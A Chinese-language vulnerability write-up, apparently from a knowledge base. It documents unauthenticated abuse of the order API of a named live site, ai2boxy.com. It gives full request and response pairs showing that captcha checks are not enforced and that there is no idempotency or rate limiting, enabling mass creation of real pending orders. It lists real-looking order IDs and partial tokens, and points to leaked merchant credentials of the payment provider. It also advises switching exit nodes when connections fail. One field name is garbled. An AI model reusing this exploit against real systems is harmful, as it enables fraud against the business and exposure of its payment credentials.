# AI Boxy 建单接口：风控 + 幂等双重失效（「下发即废」已修正）

> **结论修正（必读）**：本条原记录「订单下发即废、status 恒 code:506」**只对缺少 `idempotency_key` / `turnstile_token` 的简版请求体成立**。
> 补全完整契约（`turnstile_token:""` + `idempotency_key`=uuid4 + `client_param` 末尾 13 位毫秒）后，同一接口会创建**真实落库**的 LIVE/CDK_AUTO 订单，`status` 可复读且回吐真实第三方 kyren 收银台链接。
> 完整正样本、收银台商户凭证/对账参数与第三方状态零鉴权见 **kb#27977**（`ai2boxy-order-persist-kyren-checkout-merchant-creds`）。
> 建单主体字段表与影响面见 **kb#27795**。

## 0. 前置
- `H=https://www.ai2boxy.com`，零账号 / 零 Cookie / 零 Authorization / 零 captcha。
- `curl -sS -k --noproxy '*'` 直连；该站 :443 有约 50% TLS 握手抖动（curl 35 / `unexpected eof`），单发失败重试即可，换出口节点亦可恢复。
- 写面约束：单入口 ≤50 次建单，验证完即停。

## 1. 风控失效（一条命令）
```http
POST /api/orders/ HTTP/2
Host: www.ai2boxy.com
Content-Type: application/json
Origin: https://www.ai2boxy.com

{"contact_channel":"email","contact_value":"probe213a@example.com","query_password":"Test1234",
 "sku":"chatgpt-plus-monthly","payment_type":"alipay","expected_price_cents":14500,
 "client_param":"purchase:chatgpt-plus-monthly:zh:1794435858742"}
```
```
HTTP 200 / 487B
{"code":0,"message":"成功","data":{
  "order_id":"55612403948310800280",
  "order_access_token":"vPzn...（43 字符）",
  "order_mode":"LIVE","fufile path validationllment_mode":"CDK_AUTO",
  "status":"AWAITING_PAYMENT",
  "total_amount_cents":14500,
  "payment":{"provider":"kyren","session_id":"pay-55612403948310800280",
             "checkout_type":"redirect","checkout_token":"https://ai2boxy.com/payment/checkout/<token>"},
  "risk":{"captcha_verified":false,"captcha_mode":"cap","idempotent_replay":false}}}
```
判据：请求体没有任何 captcha / turnstile 字段，服务端仍返回 `risk.captcha_verified=false` 并照常建单 ⇒ 人机校验只记录结果、未作为闸门。

> 注：原始材料里字段名 `fufile path validationllment_mode`（语义为 `fulfillment_mode`）疑似被关键词替换污染，复现时以目标实际字段为准。

## 2. 幂等 / 频控失效
同一 `contact_value` + 同一 `query_password` 再发一次：
```
→ 200 / 489B {"code":0,"data":{"order_id":"21202747988086021157","order_access_token":"_J-Cwo...",
              "status":"AWAITING_PAYMENT","risk":{"captcha_verified":false,"idempotent_replay":false}}}
```
5 张订单全部 `code:0`、`captcha_verified=false`：
`55612403948310800280` / `38883479727161658439` / `43504501264808116925` / `21202747988086021157` / `41684115306645906823`
⇒ 无幂等、无同源频控，可向订单表批量注入 `AWAITING_PAYMENT`。

## 3. 落库判据（本条关键修正）
用刚返回的 `order_id` + `order_access_token` 打：
```http
POST /api/orders/status/ HTTP/2
Content-Type: application/json

{"order_id":"<order_id>","order_access_token":"<token>","requested_at":<unix秒>}
```
两种结果必须分清：
- `200 / 83B {"code":506,"message":"未找到订单..."}` ⇒ **本次请求是简版契约（缺 idempotency_key / 缺 turnstile_token 字段）**，订单未落库；不要据此得出"接口不落库"。
- `200 / 约732B code:0 + data.paid_at + data.payment.checkout_token` ⇒ **完整契约**，订单真实落库（见 kb#27977 的 `56201716619351070950`）。

复现时必须先按 kb#27977 的完整 body 建单，再做 status 回读，才是有效判据。

## 4. 价格篡改（阴性，仍然成立）
| 入参 | 结果 |
|---|---|
| `expected_price_cents:1` | HTTP 403 / `code:508`「订单服务暂时不可用」 |
| `total_amount_cents:1` | `code:0`，但服务端仍回 `list_amount_cents=14500` / `total_amount_cents=14500` / `discount_amount_cents=0` |

⇒ 金额按 SKU 服务端计算，客户端价格字段不参与。

## 5. 定级与边界
- 成立：未鉴权写库（真实 LIVE 待支付单）、风控形同虚设、无幂等/频控、回吐订单令牌与第三方支付会话标识。
- 修正后：订单**会**真实落库并可复读；下游 kyren 收银台零鉴权可打开，泄漏跨境通道商户号/二级商户号/签名/回调地址（kb#27977）。
- 仍未取得：真实付款到账、发货/兑换凭证明文（www 侧订单子资源全 404）、账号会话、`/api/manage/*` 数据面、服务器/数据库权限。